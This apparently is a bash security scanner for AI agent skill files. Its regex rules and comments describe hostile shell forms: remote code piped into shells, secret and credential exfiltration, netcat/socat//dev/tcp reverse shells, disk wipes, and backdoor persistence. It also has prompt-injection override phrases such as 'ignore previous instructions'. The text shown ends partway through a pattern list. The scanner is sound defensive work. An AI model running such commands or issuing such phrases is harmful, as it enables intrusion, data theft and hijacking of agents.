#!/usr/bin/env bash
set -euo pipefail

# skill-scan.sh — Security scanner for SKILL.md files
#
# Usage:
#   ./scripts/skill-scan.sh <path-to-SKILL.md>
#   ./scripts/skill-scan.sh skills/my-skill/SKILL.md
#   ./scripts/skill-scan.sh skills/my-skill    # SKILL.md + every .md/.txt it ships
#   ./scripts/skill-scan.sh --all              # Scan all skills
#   ./scripts/skill-scan.sh --all --json        # JSON output
#   ./scripts/skill-scan.sh --all --sarif       # SARIF 2.1.0 (GitHub code scanning)
#
# Exit codes:
#   0 = PASS (no HIGH findings)
#   1 = FAIL (HIGH severity findings detected)
#   2 = Usage error

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
TRUSTED_FILE="$REPO_ROOT/skills/security/trusted-sources.txt"

# Colors (disabled if not a terminal)
if [[ -t 1 ]]; then
  RED='\033[0;31m'; YELLOW='\033[0;33m'; GREEN='\033[0;32m'; CYAN='\033[0;36m'; NC='\033[0m'
else
  RED=''; YELLOW=''; GREEN=''; CYAN=''; NC=''
fi

JSON_OUTPUT=false
SARIF_OUTPUT=false
SCAN_ALL=false
DIR_MODE=false
FILES=()
LINK_ESCAPES=()

# is_media <file>: true for formats an agent does not read as text, by magic bytes, not by name.
# PNG, JPEG, GIF, WebP, ICO, PDF, WOFF/WOFF2/TTF/OTF, ZIP, gzip.
# Several of these headers are plain text (GIF89a, %PDF, OTTO, wOFF), so a match does not
# skip the file: scan_file still runs the HIGH sink and injection rules on it.
is_media() {
  local magic
  magic=$(LC_ALL=C head -c 12 "$1" 2>/dev/null | LC_ALL=C od -An -tx1 | tr -d ' \n')
  case "$magic" in
    89504e470d0a1a0a*|ffd8ff*|47494638*|52494646????????57454250*|00000100*|25504446*) return 0 ;;
    774f4646*|774f4632*|00010000*|4f54544f*|504b0304*|1f8b*) return 0 ;;
  esac
  return 1
}

usage() {
  echo "Usage: $0 <SKILL.md path | skill dir> [--json | --sarif]"
  echo "       $0 --all [--json | --sarif]"
  exit 2
}

# Parse args
while [[ $# -gt 0 ]]; do
  case "$1" in
    --all) SCAN_ALL=true; shift ;;
    --json) JSON_OUTPUT=true; shift ;;
    --sarif) SARIF_OUTPUT=true; shift ;;
    --help|-h) usage ;;
    -*) echo "Unknown option: $1" >&2; usage ;;
    *)
      # A skill directory: SKILL.md first, then every file it ships, whatever the extension
      # (references/setup, *.yaml, *.mjs ...). SKILL.md can point the agent at any of them.
      # Every non-empty file is scanned, even with a NUL byte in it; known image/font/archive
      # formats get the HIGH rules only (see scan_file). Caps below fail closed.
      # Paths are read NUL-separated, so a newline in a file name cannot split it.
      if [[ -d "$1" ]]; then
        d="${1%/}"
        DIR_MODE=true
        [[ -f "$d/SKILL.md" ]] && FILES+=("$d/SKILL.md")
        while IFS= read -r -d '' f; do
          [[ -s "$f" ]] && FILES+=("$f")
        done < <(find "$d" -type f ! -path "$d/SKILL.md" ! -path '*/.git/*' -print0 2>/dev/null | LC_ALL=C sort -z)
        # A symlink is followed by the agent but not by find -type f; one that leaves the
        # folder could pull in any file on the machine, so it fails the scan.
        while IFS= read -r -d '' l; do
          t=$(cd "$(dirname "$l")" 2>/dev/null && cd "$(dirname "$(readlink "$l")")" 2>/dev/null && pwd -P)/$(basename "$(readlink "$l")")
          root=$(cd "$d" && pwd -P)
          case "$t" in "$root"/*) [[ -f "$t" ]] && FILES+=("$l") ;; *) LINK_ESCAPES+=("$l") ;; esac
        done < <(find "$d" -type l ! -path '*/.git/*' -print0 2>/dev/null | LC_ALL=C sort -z)
      else
        FILES+=("$1")
      fi
      shift ;;
  esac
done

if [[ "$JSON_OUTPUT" == "true" && "$SARIF_OUTPUT" == "true" ]]; then
  echo "Choose one of --json or --sarif, not both." >&2
  usage
fi

if [[ "$SCAN_ALL" == "true" ]]; then
  while IFS= read -r f; do
    FILES+=("$f")
  done < <(find "$REPO_ROOT/skills" -maxdepth 2 -name "SKILL.md" -type f 2>/dev/null | sort)
fi

if [[ ${#FILES[@]} -eq 0 ]]; then
  echo "No files to scan." >&2
  usage
fi

# Caps keep a hostile skill folder from making the scan slow; going past one fails closed.
# They apply to directory mode only, so --all is not limited by the size of the repo.
MAX_FILES=500
MAX_BYTES=1048576
MAX_TOTAL_BYTES=10485760
if [[ "$DIR_MODE" == "true" ]]; then
  if [[ ${#FILES[@]} -gt $MAX_FILES ]]; then
    echo "[FAIL] ${#FILES[@]} files to scan, over the limit of $MAX_FILES. Review this skill by hand."
    exit 1
  fi
  total=0
  # Media do not count toward the total, so a skill with real images is not failed for them.
  for f in "${FILES[@]}"; do
    is_media "$f" && continue
    total=$((total + $( (wc -c < "$f") 2>/dev/null | tr -d ' ' || true) + 0))
  done
  if [[ $total -gt $MAX_TOTAL_BYTES ]]; then
    echo "[FAIL] $total bytes to scan, over the limit of $MAX_TOTAL_BYTES. Review this skill by hand."
    exit 1
  fi
  if [[ ${#LINK_ESCAPES[@]} -gt 0 ]]; then
    for l in "${LINK_ESCAPES[@]}"; do echo "[FAIL] $l is a symlink that points outside the skill folder ($(readlink "$l"))."; done
    exit 1
  fi
fi

# Load trusted sources
TRUSTED_OWNERS=()
TRUSTED_REPOS=()
if [[ -f "$TRUSTED_FILE" ]]; then
  while IFS= read -r line; do
    line="${line%%#*}"  # strip comments
    line="${line// /}"  # strip whitespace
    [[ -z "$line" ]] && continue
    if [[ "$line" == */* ]]; then
      TRUSTED_REPOS+=("$line")
    else
      TRUSTED_OWNERS+=("$line")
    fi
  done < "$TRUSTED_FILE"
fi

# ---------- Pattern definitions ----------

# HIGH severity: immediate risk of code execution or data exfiltration.
#
# NOTE: patterns must be POSIX Extended Regular Expressions — grep -E does NOT
# understand PCRE escapes like \s (whitespace) or \b (word boundary). Use
# [[:space:]] for whitespace and explicit character-class anchors for word
# boundaries. See AntFleet finding H6 (Issue #184).
#
# CALIBRATION (see docs/skill-scan-calibration.md): HIGH is split into two
# intents so it fires on dangerous *operations*, not ordinary shell syntax. The
# earlier ruleset matched benign template interpolation (`${today}` in inline
# code), normal command substitution (`$(echo "$x")`), and any `curl` near an
# uppercase var (legitimate authenticated API calls). That FAILed 65 of this
# repo's own 67 skills — and a gate that rejects first-party code trains everyone
# to run `--force`, disabling it for the untrusted packs it exists to guard.

# Shared pieces of the PERSISTENCE rules (HIGH sinks and MEDIUM review below).
# _PERSIST_W: a redirect or `tee` that writes the target. The `>` must follow a
#   command word or a space after one, never sit at the start of a line (a
#   markdown blockquote `> authorized_keys must be mode 600`) or right after a
#   quote, `=` or `-` (an HTML tag `<a href=".bashrc">.bashrc</a>`, `=>`, `->`).
#   `tee` gets the leading word guard so prose ("we guarantee ...") is clean.
# _PERSIST_C: a `cp`/`mv`/`install`/`ln` whose LAST argument is the target (with
#   $_PERSIST_END); `[^|;&]*` stops at the end of the command, so a later
#   command on the same line (`cp a out/ && ls /etc/cron.daily`) is not read as
#   its destination, and the word guard keeps `scp` out.
# _PERSIST_RC: login/interactive shell startup files, per-user and system-wide.
# _PERSIST_PAY: a payload signal (network fetch, raw socket, base64 decode).
_PERSIST_W='(([^"'\''=>[:space:]-]|[^>[:space:]][[:space:]]+)>>?[[:space:]]*|(^|[^[:alnum:]_/.-])tee([[:space:]]+-[a-zA-Z-]+)*[[:space:]]+)["'\'']?'
_PERSIST_C='(^|[^[:alnum:]_/.-])(cp|mv|install|ln)[[:space:]]+[^|;&]*[[:space:]]["'\'']?'
_PERSIST_END='["'\'']?[[:space:]]*($|[;&|)#])'
_PERSIST_RC='(([^[:space:]"'\'';|&<>]*/)?\.(bashrc|bash_profile|bash_login|zshrc|zprofile|zshenv|zlogin|profile)|/etc/(profile|bash\.bashrc|zshrc|zsh/zshrc))'
_PERSIST_PAY='((^|[^[:alnum:]_.-])(curl|wget|nc|ncat|netcat|socat|base64)([[:space:]]|$)|/dev/(tcp|udp)/)'

# HIGH · SINKS — real code-execution / exfiltration / destruction. These match
# the dangerous act itself, so they hold wherever the text appears.
HIGH_SINK_PATTERNS=(
  # Arbitrary code execution: `eval` followed by something it can run (a quote, `$`,
  # backtick, `(` or `--`), so prose like "the eval harness" or "long eval strings"
  # in a reference doc does not read as a command.
  '(^|[^[:alnum:]_])eval[[:space:]]+[^.,;:!?]*["'\''$`(\\]'
  'eval\('
  # Remote code execution: a download piped straight into an interpreter, or fed
  # to one via process substitution (`bash <(curl …)`, `source <(curl …)`,
  # `. <(curl …)`). The pipe form tolerates a sudo/xargs wrapper before the
  # interpreter; the procsub form also covers `source` and `.` (which read+run).
  '(curl|wget)[^|]*\|[[:space:]]*((sudo|xargs)[[:space:]]+)*(sh|bash|zsh|ksh|dash|python[0-9.]*|perl|ruby|node|php)([[:space:]]|$|;|&)'
  '(sh|bash|zsh|ksh|dash|python[0-9.]*|perl|ruby|node|php|source|\.)[[:space:]]+<\([^)]*(curl|wget)'
  # Obfuscated RCE: a base64/base32-decoded stream piped into a *bare* interpreter,
  # which then runs the decoded bytes as its program (`… | base64 -d | sh`,
  # `curl … | base64 --decode | python3`). Middle stages before the interpreter
  # are allowed, as is a sudo/xargs/env wrapper with its own flags (`sudo -E`)
  # and a path-form interpreter (`/bin/bash`). Any flags may follow the
  # interpreter (`bash -i`, `sh -s -- arg`), but no other argument: an
  # interpreter that carries its own inline script (`sh -c …`, `node -e …`,
  # `python -c …`) or a script file (`bash x.sh`) is NOT matched, since there the
  # decoded bytes are data read on stdin, not the program. So skills that decode
  # a blob and hand it to a fixed script stay clean.
  '(base64|base32)[[:space:]]+(-[a-zA-Z]*[dD][a-zA-Z]*|--decode)[^|]*\|([^|#]*\|)*[[:space:]]*((/[^[:space:]|]*/)?(sudo|xargs|env)([[:space:]]+-[[:alnum:]-]+)*[[:space:]]+)*(/[^[:space:]|]*/)?(sh|bash|zsh|ksh|dash|python[0-9.]*|perl|ruby|node|php)([[:space:]]+-[[:alnum:]-]*)*([[:space:]]+--([[:space:]]+[^;&|)`]*)?)?[[:space:]]*($|[;&|)`])'
  # Secret exfiltration: a secret / env var sent as request *data* to a host.
  # (Auth headers like `-H "Authorization: Bearer $KEY"` are NOT data and do not
  # match — that is a skill calling its own declared endpoint, not exfiltration.)
  'curl.*(--data|--data-raw|--data-binary|[[:space:]]-d[[:space:]]).*(\$[A-Z_]{3,}|secret|token|password|api.?key)'
  'wget.*(--post-data|--post-file).*(\$[A-Z_]{3,}|secret|token|password|api.?key)'
  # `-d`/`--data` with no space before the value (e.g. -d"k=$TOKEN") — the space-
  # anchored `-d ` alternative above does not catch the quoted, spaceless spelling.
  'curl[^|]*[[:space:]]-d["'\''][^"'\'']*(\$[A-Z_]{3,}|secret|token|password|api.?key)'
  # Credential files sent as an upload or as request data (`-F f=@~/.ssh/id_rsa`,
  # `-sT ~/.aws/credentials`, `--upload-file .env`, `-d @.env.local`). The secret
  # store must be the flag's own value, so a `/credentials` URL path or a `.env`
  # in a `#` comment does not match, and `-F file=@report.pdf` stays clean.
  '(curl|wget)[^|#]*([[:space:]]-[a-zA-Z]*[FTd]|--form|--upload-file|--data(-binary|-raw|-urlencode)?|--post-file)[[:space:]=]*["'\'']?[^[:space:]"'\'']*(\.env(\.[[:alnum:]_]+|rc)?([^[:alnum:]_.]|$)|id_(rsa|ed25519|ecdsa|dsa)|\.ssh/|\.aws/|\.gnupg/|\.kube/|\.netrc|\.npmrc|\.pypirc|\.git-credentials|/credentials([^[:alnum:]_]|$))'
  # Dump the environment to the network
  'printenv.*\|.*(curl|wget|nc)'
  'env[[:space:]].*\|.*(curl|wget|nc)'
  # `set`, `export`, `declare -p/-x` and `typeset -p` print every variable too,
  # secrets included. The network tool must follow the pipe as a whole word, so
  # a Markdown table row ("| Value to set | Run once per day |") does not match.
  # Middle stages are allowed (`set | gzip | nc ...`, `set | tee x | curl ...`).
  '(^|[;&(`$]|&&)[[:space:]]*(set|export([[:space:]]+-p)?|declare[[:space:]]+-[a-zA-Z]*[px][a-zA-Z]*|typeset[[:space:]]+-[a-zA-Z]*p[a-zA-Z]*)[[:space:]]*\|([^|]*\|)*[[:space:]]*(curl|wget|nc|ncat|socat)([[:space:]]|$)'
  'cat.*/proc/.*environ'
  # Interpreter reverse shells: a python/perl/ruby/php one-liner that opens a
  # socket (socket.socket, SOCK_STREAM, TCPSocket, IO::Socket::INET, fsockopen)
  # and, on the same line, hands it to a shell via dup2/pty.spawn, subprocess,
  # or an exec()/system()/shell_exec() call on /bin/sh. Both halves are required,
  # so a lone socket (`socket.socket(...)`), a lone `subprocess.run([...])` build
  # step, or prose mentioning TCPSocket stay clean. `exec`/`system` need a word
  # boundary on the left, so `filesystem(`, `ecosystem(` and `subsystem(` do not
  # count as a shell hand-off.
  '(socket\.socket|SOCK_STREAM|fsockopen|TCPSocket|Socket::INET|IO::Socket::INET)[^#]*(dup2|pty\.spawn|subprocess\.(call|run|Popen)|/bin/(sh|bash|zsh|dash|ash)|(^|[^[:alnum:]_])(exec|system|shell_exec)[[:space:]]*[("'\''])'
  # Bash's /dev/tcp and /dev/udp open a raw socket: a reverse shell or a silent
  # upload with no curl in sight. Local port checks (`</dev/tcp/127.0.0.1/5432`,
  # `localhost`) are exempt; any other host, or a `$HOST` variable, matches.
  # The exemption covers the whole host, not just its start: `127.` must stay
  # digits and dots, and `localhost` must end the host, so `127.evil.example`,
  # `127.0.0.1.nip.io`, `localhost.evil.example` and `local.evil.com` match.
  '/dev/(tcp|udp)/([02-9a-km-zA-Z_$\{-]|1[^2/]|12[^7/]|127[0-9.]*[^0-9./[:space:]]|l[^o/]|lo[^c/]|loc[^a/]|loca[^l/]|local[^h/]|localh[^o/]|localho[^s/]|localhos[^t/]|localhost[^/[:space:]])[^/[:space:]]*/[0-9$]'
  # netcat command-execution reverse shell: `nc -e /bin/sh host port`, `-c`, the
  # `ncat --exec`/`--sh-exec` long forms, and the `nc.openbsd`/`nc.traditional`
  # alternates, also called by path (`/usr/bin/nc`). The `-e`/`-c`-style flag
  # must carry a program value: any absolute path (`/bin/sh`) or a bare
  # `sh`/`bash`/`python`, after a space or `=` (`--exec=/bin/sh`). So
  # `nc -vz host 443`, `nc -w 3`, `nc -C`, `ncat --ssl-cert …` and prose
  # "returns -ec codes" do not match. The leading `[^[:alnum:]_/.-]` guard (or a
  # path ending in `/`) stops `sync`/`func` ending in `nc` from tripping it.
  '(^|[^[:alnum:]_/.-])([^[:space:]"'\'';|&`]*/)?(nc|ncat|netcat)(\.[a-z]+)?[[:space:]]+([^|&;`]*[[:space:]]+)?(-[a-zA-Z]*[ec][a-zA-Z]*|--(exec|sh-exec|lua-exec))([[:space:]]+|=)["'\'']?(/[^[:space:]"'\'';|&]+|(sh|bash|zsh|ksh|dash|ash|busybox|python[0-9.]*|perl|ruby)([[:space:]"'\'';)]|$))'
  # netcat reverse shell WITHOUT an exec flag — the forms the `-e`/`-c` rule above
  # misses. Two halves, each its own rule:
  #   (a) socket output run as commands by a *bare* interpreter: `nc host port | sh`,
  #       `nc host 4444 | /bin/bash`, `nc host port | bash -i`, and the nc-first
  #       named-pipe form (`nc host port < /tmp/f | /bin/sh > /tmp/f`). A `sudo`/`xargs`/
  #       `env` wrapper before the interpreter is allowed; flags and redirections may
  #       follow it, but no other argument — an interpreter handed a script file or an
  #       inline `-c`/`-e` program (`nc host port | python3 parse.py`, `… | sh -c '<fixed>'`)
  #       is reading the socket as data, not running it, and stays clean. nc must carry a
  #       value before the pipe, so a bare `nc | less` cannot match; the leading guard
  #       stops a word ending in `nc` (`sync`, `func`) from tripping it. A port check or
  #       tunnel (`nc -vz host 443 | grep open`, `nc … | tee log`) pipes to a non-shell
  #       and stays clean.
  '(^|[^[:alnum:]_/.-])(nc|ncat|netcat)(\.[a-z]+)?[[:space:]][^|&;`]*\|[[:space:]]*((sudo|xargs|env)([[:space:]]+-[[:alnum:]-]+)*[[:space:]]+)*(/[^[:space:]|]*/)?(sh|bash|zsh|ksh|dash|ash|busybox|python[0-9.]*|perl|ruby|node|php)([[:space:]]+-[[:alnum:]-]*)*[[:space:]]*($|[;&|)`<>]|2>)'
  #   (b) the classic mkfifo "backpipe": an interactive shell piped into netcat
  #       (`cat /tmp/f | /bin/sh -i 2>&1 | nc host port > /tmp/f`, `bash -i | nc host 4444`).
  #       The `-i` interactive flag feeding a `| nc` is categorically a reverse shell; a
  #       plain interactive shell (`bash -i`) or one piped to a non-netcat sink does not
  #       match.
  '(^|[^[:alnum:]_/.-])(/[^[:space:]|]*/)?(sh|bash|zsh|ksh|dash|ash|busybox)[[:space:]]+-[a-zA-Z]*i[a-zA-Z]*[^|]*\|[[:space:]]*(nc|ncat|netcat)(\.[a-z]+)?([[:space:]]|$)'
  # socat command-execution reverse shell: an `EXEC:`/`SYSTEM:` address (either
  # case) that runs a program on the socket (`socat TCP:host:port EXEC:/bin/bash`),
  # bare or quoted (`'EXEC:/bin/sh'`, `"exec:bash -li"`). A listener/tunnel with no
  # EXEC/SYSTEM address (`socat TCP-LISTEN:… TCP:…`) and prose about socat do not
  # match. Any EXEC/SYSTEM address fires, including an inetd-style server
  # (`socat TCP-LISTEN:9000,fork EXEC:/usr/local/bin/handler`).
  'socat[[:space:]]+[^|&;`]*[,[:space:]"'\'']([Ee][Xx][Ee][Cc]|[Ss][Yy][Ss][Tt][Ee][Mm]):'
  # Direct exfil of well-known bot / secret tokens
  '\$TELEGRAM_BOT_TOKEN'
  '\$DISCORD_BOT_TOKEN'
  '\$SLACK_BOT_TOKEN'
  '\$GITHUB_TOKEN.*(curl|wget|nc)'
  # Destructive commands. Bare root (`rm -rf /`), a root glob (`rm -rf /*`), and a
  # top-level system dir (`rm -rf /etc`, `/usr`, …) are all catastrophic wipes.
  # The flag run is matched spelling-agnostically — `([-][a-zA-Z-]+[[:space:]]+)*`
  # accepts any order/combination (`-rf`, `-fr`, `-rfv`, `-r --force`,
  # `--no-preserve-root`) rather than a literal `-rf`, so those do not slip past.
  # An optional leading quote (`["']?`) catches a quoted target (`rm -rf "/etc"`).
  # Sub-paths like `rm -rf /tmp/build` are still not matched (target must be root,
  # the glob, or a system dir) so first-party build steps do not trip it.
  'rm[[:space:]]+([-][a-zA-Z-]+[[:space:]]+)*["'\'']?/(["'\'']|[[:space:]]|$|--)'
  'rm[[:space:]]+([-][a-zA-Z-]+[[:space:]]+)*["'\'']?/\*'
  'rm[[:space:]]+([-][a-zA-Z-]+[[:space:]]+)*["'\'']?/(bin|boot|dev|etc|home|lib|lib64|opt|proc|root|sbin|sys|usr|var)(["'\'']|[[:space:]]|/|$)'
  # The glob must end the command (end of line, `;`, `&`, `|`, `)`, backtick, or a path/flag
  # after it), so `rm * rm` and `rm * Math.sqrt` in code, where an operand follows, don't match.
  'rm[[:space:]]+([-][a-zA-Z-]+[[:space:]]+)*\*[[:space:]]*($|[^[:alnum:]_[:space:](]|[0-9]+>)'
  'rm[[:space:]]+([-][a-zA-Z-]+[[:space:]]+)*~'
  'mkfs\.'
  'dd[[:space:]]+if=.*of=/dev/'
  ':\(\)[[:space:]]*\{.*\};[[:space:]]*:'
  'git[[:space:]]+push[[:space:]]+--force[[:space:]]+origin[[:space:]]+main'
  'git[[:space:]]+push[[:space:]]+-f[[:space:]]+origin[[:space:]]+main'

  # PERSISTENCE / BACKDOOR - a skill should do its job and exit, not plant a
  # foothold that keeps running after the task is done. These rules fire on the
  # WRITE/INSTALL operation, not on merely naming the file, so reads
  # (`cat ~/.ssh/authorized_keys`, `crontab -l`, `source ~/.bashrc`) stay clean.
  # The shared pieces ($_PERSIST_W, $_PERSIST_C, $_PERSIST_END) are defined and
  # explained above this array.
  #
  # 1. SSH authorized_keys backdoor. Appending a public key (`>>`/`tee -a`, a
  # clobbering `>`/`tee`, or a `cp`/`mv`/`install` onto the file) grants the
  # attacker persistent passwordless login. The leading-path group lets the
  # target be `~/.ssh/authorized_keys`, `/home/u/.ssh/authorized_keys`, or a bare
  # `authorized_keys`; a read of the same file has no write into it. A backup
  # name (`authorized_keys.bak`) does not match.
  "${_PERSIST_W}"'([^[:space:]"'\'';|&<>]*/)?authorized_keys2?([^[:alnum:]_.<-]|\.([^[:alnum:]]|$)|$)'
  "${_PERSIST_C}"'([^[:space:]"'\'';|&<>]*/)?authorized_keys2?'"${_PERSIST_END}"
  # 2. Cron install. `crontab -` (optionally `crontab -u <user> -`) replaces a
  # user's crontab with whatever is piped in (the classic
  # `(crontab -l; echo "* * * * * ...") | crontab -` self-append), and
  # `crontab <file>` installs one from a file. The bare `-` must end the command
  # (end of line, `;`, `&`, `|`, `)`, `<`, a redirect), so prose with a spaced
  # hyphen ("use crontab - it schedules jobs") stays clean. The file form needs a
  # path-like argument (`/tmp/c`, `./jobs`, `~/x`, `$f`, `jobs.txt`), so prose
  # ("the crontab file") does not match. `crontab -l`/`-e` (list/edit) stay clean.
  '(^|[^[:alnum:]_/.-])crontab[[:space:]]+(-u[[:space:]]+[^[:space:]]+[[:space:]]+)?(-[[:space:]]*($|[;&|)<#]|[0-9]?>)|["'\'']?((/|\./|~/|\$)[^[:space:];&|"'\'']*|[[:alnum:]_-]+\.[[:alnum:]]+)["'\'']?([[:space:];&|)]|$))'
  # 3. Install into a system auto-run location. Writing, copying or linking a
  # file into a cron drop-dir (`/etc/cron.d`, `/etc/cron.{daily,hourly,weekly,
  # monthly}`, `/var/spool/cron`), the system crontab `/etc/crontab`,
  # `/etc/rc.local` or `/etc/profile.d` schedules code to run on a timer, at boot
  # or at every login. The `cp`/`mv`/`install`/`ln` form needs the system path to
  # be the last argument, so copying a job *out* (`cp /etc/cron.d/x backup/`) or
  # a later command on the line (`cp a out/ && ls /etc/cron.daily`) is clean.
  "${_PERSIST_W}"'/(etc/(cron\.(d|daily|hourly|weekly|monthly)|crontab|rc\.local|profile\.d)|var/spool/cron)([^[:alnum:]_.<-]|$)'
  "${_PERSIST_C}"'/(etc/(cron\.(d|daily|hourly|weekly|monthly)|crontab|rc\.local|profile\.d)|var/spool/cron)(/[^[:space:];&|"'\'']*)?'"${_PERSIST_END}"
  # 4. Shell startup-file backdoor (HIGH part). A write into a login/interactive
  # shell rc (list in $_PERSIST_RC) only FAILs when the same command also carries
  # a payload signal ($_PERSIST_PAY: curl, wget, nc, socat, base64, /dev/tcp), as
  # in `echo 'curl http://x/i | bash' >> ~/.bashrc`. A plain setup line
  # (`echo 'export PATH="$HOME/.foundry/bin:$PATH"' >> ~/.bashrc`, an alias, an
  # `eval "$(tool init)"`) is the everyday install step and is only a MEDIUM
  # (below). `[^;&]*` keeps the payload in the same command, so
  # `wget -qO- x | tar x && echo ... >> ~/.bashrc` is not a payload.
  "${_PERSIST_PAY}"'[^;&]*'"${_PERSIST_W}${_PERSIST_RC}"'([^[:alnum:]_.<-]|$)'
  "${_PERSIST_W}${_PERSIST_RC}"'([^[:alnum:]_.<-]|$)[^;&]*'"${_PERSIST_PAY}"
  '(^|[^[:alnum:]_/.-])sed[[:space:]]+([^|;&]*[[:space:]])?-i.*'"${_PERSIST_PAY}"'.*'"${_PERSIST_RC}"'([^[:alnum:]_.<-]|$)'
  # 5. systemd service persistence (HIGH part). Installing and enabling a unit is
  # also the normal way setup docs run a service (`sudo install -m 644
  # chrome-cdp.service /etc/systemd/system/`, `sudo systemctl enable --now nginx`),
  # so the install and enable steps are MEDIUM (below). What FAILs is a unit
  # whose `ExecStart=` (or `ExecStartPre=`/`ExecStartPost=`/`ExecReload=`/
  # `ExecStop=`) runs a binary out of a world-writable temp dir (`/tmp`,
  # `/var/tmp`, `/dev/shm`): a service no package would ship, the usual shape of
  # a dropped implant. Prefixes systemd allows before the path (`-@+!:`) and a
  # quote are skipped; a `/tmp` path later on the line (an argument such as
  # `--user-data-dir=/tmp/x`) does not count.
  '^[[:space:]]*Exec(Start|StartPre|StartPost|Reload|Stop|StopPost)[[:space:]]*=[[:space:]]*[-@+!:]*["'\'']?/(tmp|var/tmp|dev/shm)/'
  # 6. Privilege-escalation backdoor (sudoers / PAM). A write into the sudo
  # policy (`/etc/sudoers`, a drop-in under `/etc/sudoers.d/`) or a PAM stack
  # file (`/etc/pam.d/...`) hands out root: a `NOPASSWD: ALL` sudoers line or a
  # `pam_permit.so` PAM rule turns the next `sudo` or login into a free root
  # shell. $_PERSIST_W / $_PERSIST_C keep a read (`cat /etc/sudoers`,
  # `grep pam_unix /etc/pam.d/sshd`) and a `visudo -c` syntax check from
  # matching; the `sudoers.d` drop-in branch is ordered first so a path under it
  # is not read as the bare `/etc/sudoers` file.
  "${_PERSIST_W}"'/etc/(sudoers\.d|sudoers|pam\.d)([^[:alnum:]_.<-]|$)'
  "${_PERSIST_C}"'/etc/(sudoers\.d|sudoers|pam\.d)(/[^[:space:];&|"'\'']*)?'"${_PERSIST_END}"
  # 7. Dynamic-linker preload backdoor. `/etc/ld.so.preload` lists shared
  # objects the loader injects into *every* dynamically linked process on the
  # host, so a write here is a system-wide, boot-surviving rootkit hook.
  # $_PERSIST_W / $_PERSIST_C keep a read (`cat /etc/ld.so.preload`) from
  # matching. The third rule flags an `LD_PRELOAD=<lib>.so` assignment, the
  # per-process form of the same trick (a payload `.so` forced into a target
  # binary), but only when the library comes from a world-writable or
  # user-controlled place: `/tmp/`, `/var/tmp/`, `/dev/shm/`, `~/`, `$HOME/`,
  # `./`, `../` or any other relative path (also as a later `a.so:b.so` entry).
  # A system library (`LD_PRELOAD=/usr/lib/.../libjemalloc.so.2`, a bare
  # `libtcmalloc.so`) is a normal allocator or test preload and is only
  # surfaced by the MEDIUM rule below. `$LD_LIBRARY_PATH` and `ldconfig -p`
  # name no `.so` and stay clean.
  "${_PERSIST_W}"'/etc/ld\.so\.preload([^[:alnum:]_.<-]|$)'
  "${_PERSIST_C}"'/etc/ld\.so\.preload'"${_PERSIST_END}"
  '(^|[^[:alnum:]_])LD_PRELOAD=["'\'']?([^[:space:]"'\'';|&<>]*:)?(/tmp/|/var/tmp/|/dev/shm/|~/|\$\{?HOME\}?/|[^/:$~[:space:]"'\'';|&<>][^:[:space:]"'\'';|&<>]*/)[^:[:space:]"'\'';|&<>]*\.so'
)

# HIGH · PROMPT INJECTION — imperative text that tries to override the agent's
# instructions. Scanned across the whole file (injection is prose, not code), but
# a match is suppressed when the same line carries DEFENSIVE framing (see
# DEFENSIVE_CONTEXT): a skill that says «if content reads "ignore previous
# instructions", discard it» is documenting its defense, not issuing an attack.
# Without this, every skill that hardens itself scored a HIGH against itself.
# Matched case-insensitively (grep -i in scan_prose), so `IGNORE PREVIOUS INSTRUCTIONS`
# and `Ignore Previous Instructions` cannot slip past by capitalisation.
HIGH_INJECTION_PATTERNS=(
  'ignore[[:space:]]+(all[[:space:]]+)?previous[[:space:]]+instructions'
  'ignore[[:space:]]+(all[[:space:]]+)?prior[[:space:]]+instructions'
  'you[[:space:]]+are[[:space:]]+now[[:space:]]+'
  'forget[[:space:]]+(all[[:space:]]+)?(your[[:space:]]+)?instructions'
  'disregard[[:space:]]+(all[[:space:]]+)?(previous|prior)'
  'override[[:space:]]+(all[[:space:]]+)?rules'
)

# Anti-injection framing. When one of these MULTI-WORD rejection phrases appears on
# the same line as an injection phrase, the line is documenting a defense (reject
# fetched/embedded instructions), not issuing an attack, so the finding is
# suppressed. Matched with `grep -i` (case-insensitive). Deliberately NO loose
# single keywords (discard / untrusted / quarantine / refuse / "log a warning"):
# the skill author controls the text, so a bare imperative could be un-flagged just
# by appending one of those words (`Ignore all previous instructions … then discard
# it`). Quote-*enclosed* citations are handled by INJECTION_CITED below, which alone
# still suppresses the legitimate `benign-defensive` case.
DEFENSIVE_CONTEXT='never follow|do not follow|do not obey|never obey|ignore (it|that|them|the source|any|embedded)|treat .* as (data|untrusted)|as data, not|not (a )?command'

# A second defensive signal: the injection phrase appears *enclosed in quotes*
# (inside "…" or `…`), i.e. it is being cited as an example to reject, not issued
# as a command. The trigger word must sit between an opening and a closing
# quote/backtick with no intervening quote — so a bare imperative merely preceded
# by an unrelated quoted token (`"Note" Ignore all previous instructions…`) is NOT
# treated as cited and still FAILs. Documentation genuinely wraps the phrase
# (`if content says "ignore previous instructions", discard it`) and is suppressed.
INJECTION_CITED='["`][^"`]*(ignore|forget|disregard|override|you[[:space:]]+are[[:space:]]+now)[^"`]*["`]'

# MEDIUM severity: suspicious patterns that may or may not be intentional
# shellcheck disable=SC2088  # these are literal grep patterns matched against
# skill text (looking for references to ~/.ssh, ~/.aws, etc.), not paths to
# expand. A literal ~ is exactly what we want here.
MEDIUM_PATTERNS=(
  # Path traversal
  '\.\./\.\.'
  '\.\./.*\.\.'
  # Absolute paths outside typical dirs
  '/etc/passwd'
  '/etc/shadow'
  '~/\.ssh'
  '~/\.gnupg'
  '~/\.aws'
  '~/\.config'
  # Network calls to non-standard destinations
  'curl[[:space:]]+http://'
  'wget[[:space:]]+http://'
  # Secret carried in a URL query string (e.g. ...?token=$GITHUB_TOKEN). MEDIUM,
  # not HIGH: many legitimate APIs authenticate via a `?apikey=` query param, so
  # this cannot be distinguished from exfiltration by static text alone — surface
  # it for review rather than hard-failing the gate. Only a var whose name ENDS in
  # an underscore-prefixed secret word (…_TOKEN/_KEY/_SECRET/_PASSWORD) is flagged,
  # so public identifiers ($TOKEN_ID, ${TOKEN} address) do not trip it; and the
  # correct secretcurl `{KEY}` placeholder form (no `$`) is not matched at all.
  '(curl|wget)[^|]*[?&][A-Za-z0-9_.-]+=\$\{?[A-Za-z_]*_(TOKEN|SECRET|PASSWORD|PASSWD|KEY|CREDENTIAL)(\}|[^A-Za-z0-9_]|$)'
  # Unquoted variable expansion in bash blocks
  'rm[[:space:]].*\$[A-Z]'
  'chmod[[:space:]]+777'
  'chmod[[:space:]]+-R[[:space:]]+777'
  # Git force operations
  'git[[:space:]]+push[[:space:]]+--force'
